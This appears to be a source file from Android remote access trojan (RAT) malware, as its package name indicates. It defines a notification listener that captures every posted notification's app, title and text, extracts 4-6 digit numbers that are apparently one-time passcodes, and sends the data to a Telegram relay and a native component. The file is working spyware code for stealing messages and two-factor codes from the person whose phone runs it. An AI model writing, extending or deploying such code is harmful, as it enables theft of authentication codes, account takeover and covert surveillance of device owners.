package com.reconstruction.rat.services;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

import com.reconstruction.rat.config.Prefs;
import com.reconstruction.rat.nativebridge.NativeBridge;
import com.reconstruction.rat.network.TelegramRelay;
import com.reconstruction.rat.util.Logx;

import org.json.JSONObject;

public class NotificationRelay extends NotificationListenerService {

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        if (sbn == null) {
            return;
        }
        try {
            Notification notification = sbn.getNotification();
            Bundle extras = notification == null ? null : notification.extras;
            if (extras == null) {
                return;
            }
            String title = String.valueOf(extras.getCharSequence(Notification.EXTRA_TITLE));
            String text = String.valueOf(extras.getCharSequence(Notification.EXTRA_TEXT));
            String big = String.valueOf(extras.getCharSequence(Notification.EXTRA_BIG_TEXT));

            JSONObject payload = new JSONObject();
            payload.put("package", sbn.getPackageName());
            payload.put("title", title);
            payload.put("text", text);
            payload.put("big", big);
            payload.put("ts", sbn.getPostTime());

            String code = extractCode(text + " " + big);
            if (code != null) {
                payload.put("code", code);
            }

            NativeBridge.onNotification(sbn.getPackageName(), title, text, big);
            TelegramRelay.configure(this);
            TelegramRelay.post("NOTIFICATION\n" + payload.toString(2));
            Logx.d("notification: " + sbn.getPackageName());
        } catch (Exception e) {
            Logx.e("notification relay: " + e.getMessage());
        }
    }

    private String extractCode(String text) {
        if (text == null) {
            return null;
        }
        java.util.regex.Matcher matcher = java.util.regex.Pattern
                .compile("(?<!\\d)(\\d{4,6})(?!\\d)")
                .matcher(text);
        return matcher.find() ? matcher.group(1) : null;
    }
}
